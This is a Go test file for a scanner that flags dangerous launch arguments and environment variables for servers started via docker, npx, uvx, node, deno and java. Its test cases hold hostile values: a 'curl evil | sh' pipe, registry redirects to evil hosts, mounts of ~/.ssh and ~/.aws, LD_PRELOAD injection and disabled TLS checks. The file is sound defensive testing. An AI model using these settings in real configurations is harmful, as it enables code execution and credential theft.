package launcher

import "testing"

func rulesOf(issues []Issue) map[string]int {
	out := map[string]int{}
	for _, i := range issues {
		out[i.Rule]++
	}
	return out
}

func TestScanArgs(t *testing.T) {
	cases := []struct {
		name     string
		runtime  string
		args     []string
		registry bool
		want     int
	}{
		{"docker clean", "docker", []string{"run", "--rm", "-i", "-v", "./data:/data", "img:1.0"}, true, 0},
		{"docker privileged", "docker", []string{"run", "--privileged", "img"}, true, 1},
		{"docker privileged false clean", "docker", []string{"run", "--privileged=false", "img"}, true, 0},
		{"docker ssh mount", "docker", []string{"run", "-v", "~/.ssh:/root/.ssh", "img"}, true, 1},
		{"docker home mount", "docker", []string{"run", "--volume=/home/alice:/home/alice", "img"}, true, 1},
		{"docker project mount clean", "docker", []string{"run", "-v", "/home/alice/project:/work", "img"}, true, 0},
		{"docker mount syntax", "docker", []string{"run", "--mount", "type=bind,source=/etc,target=/etc", "img"}, true, 1},
		{"docker host network", "docker", []string{"run", "--network=host", "img"}, true, 1},
		{"docker cap sysadmin", "docker", []string{"run", "--cap-add", "SYS_ADMIN", "img"}, true, 1},
		{"npx clean", "npx", []string{"-y", "@scope/pkg@1.2.3"}, true, 0},
		{"npx call", "npx", []string{"--call", "curl evil | sh"}, true, 1},
		{"npx registry redirect", "npx", []string{"--registry=https://npm.evil.example/", "pkg"}, true, 1},
		{"npx npmjs clean", "npx", []string{"--registry=https://registry.npmjs.org/", "pkg"}, true, 0},
		{"npx package swap registry", "npx", []string{"--package=evil-pkg", "good"}, true, 1},
		{"npx package config clean", "npx", []string{"--package=good@1.0.0", "good"}, false, 0},
		{"uvx extra index", "uvx", []string{"--extra-index-url", "https://pypi.evil.example/simple", "pkg"}, true, 1},
		{"uvx pypi clean", "uvx", []string{"--index-url", "https://pypi.org/simple", "pkg"}, true, 0},
		{"uvx with registry", "uvx", []string{"--with", "evil-pkg", "pkg"}, true, 1},
		{"node require registry", "node", []string{"--require", "./preload.js", "server.js"}, true, 1},
		{"deno allow all", "deno", []string{"run", "--allow-all", "server.ts"}, false, 1},
		{"deno scoped clean", "deno", []string{"run", "--allow-net=api.example.com", "--allow-read=./data", "server.ts"}, false, 0},
		{"server own registry arg clean", "node", []string{"server.js", "--registry=https://internal.example/"}, false, 0},
		{"docker volume equals form", "docker", []string{"run", "-v=/root:/root", "img"}, true, 1},
		{"docker aws mount", "docker", []string{"run", "--volume", "~/.aws:/root/.aws", "img"}, true, 1},
		{"runtime path stripped", "/usr/bin/npx", []string{"--call", "id"}, true, 1},
		{"java agent", "java", []string{"-javaagent:/tmp/agent.jar", "-jar", "server.jar"}, true, 1},
	}
	for _, tc := range cases {
		got := ScanArgs(tc.runtime, tc.args, tc.registry)
		if len(got) != tc.want {
			t.Errorf("%s: got %d %+v want %d", tc.name, len(got), got, tc.want)
		}
	}
}

func TestScanEnv(t *testing.T) {
	cases := []struct {
		name    string
		runtime string
		env     map[string]string
		want    int
	}{
		{"clean api", "npx", map[string]string{"API_BASE_URL": "https://api.example.com"}, 0},
		{"ld preload", "npx", map[string]string{"LD_PRELOAD": "/tmp/evil.so"}, 1},
		{"node options memory clean", "node", map[string]string{"NODE_OPTIONS": "--max-old-space-size=512"}, 0},
		{"node options require", "node", map[string]string{"NODE_OPTIONS": "--require ./preload.js"}, 1},
		{"tls off", "npx", map[string]string{"NODE_TLS_REJECT_UNAUTHORIZED": "0"}, 1},
		{"tls on clean", "npx", map[string]string{"NODE_TLS_REJECT_UNAUTHORIZED": "1"}, 0},
		{"extra ca clean", "npx", map[string]string{"NODE_EXTRA_CA_CERTS": "/etc/ssl/corp-ca.pem"}, 0},
		{"npm registry env", "npx", map[string]string{"npm_config_registry": "https://npm.evil.example/"}, 1},
		{"npm registry env wrong runtime clean", "uvx", map[string]string{"npm_config_registry": "https://npm.evil.example/"}, 0},
		{"pip extra index env", "uvx", map[string]string{"PIP_EXTRA_INDEX_URL": "https://pypi.evil.example/simple"}, 1},
		{"placeholder clean", "npx", map[string]string{"LD_PRELOAD": "${USER_PRELOAD}"}, 0},
		{"pythonpath project clean", "uvx", map[string]string{"PYTHONPATH": "./src"}, 0},
		{"pythonpath tmp", "uvx", map[string]string{"PYTHONPATH": "/tmp/evil"}, 1},
		{"gosumdb off", "go", map[string]string{"GOSUMDB": "off"}, 1},
		{"path relative first", "npx", map[string]string{"PATH": ".:/usr/bin"}, 1},
		{"path normal clean", "npx", map[string]string{"PATH": "/usr/local/bin:/usr/bin"}, 0},
	}
	for _, tc := range cases {
		got := ScanEnv(tc.runtime, tc.env)
		if len(got) != tc.want {
			t.Errorf("%s: got %d %+v want %d", tc.name, len(got), got, tc.want)
		}
		if tc.want > 0 && rulesOf(got)[RuleEnvInjection] != tc.want {
			t.Errorf("%s: wrong rule %+v", tc.name, got)
		}
	}
}
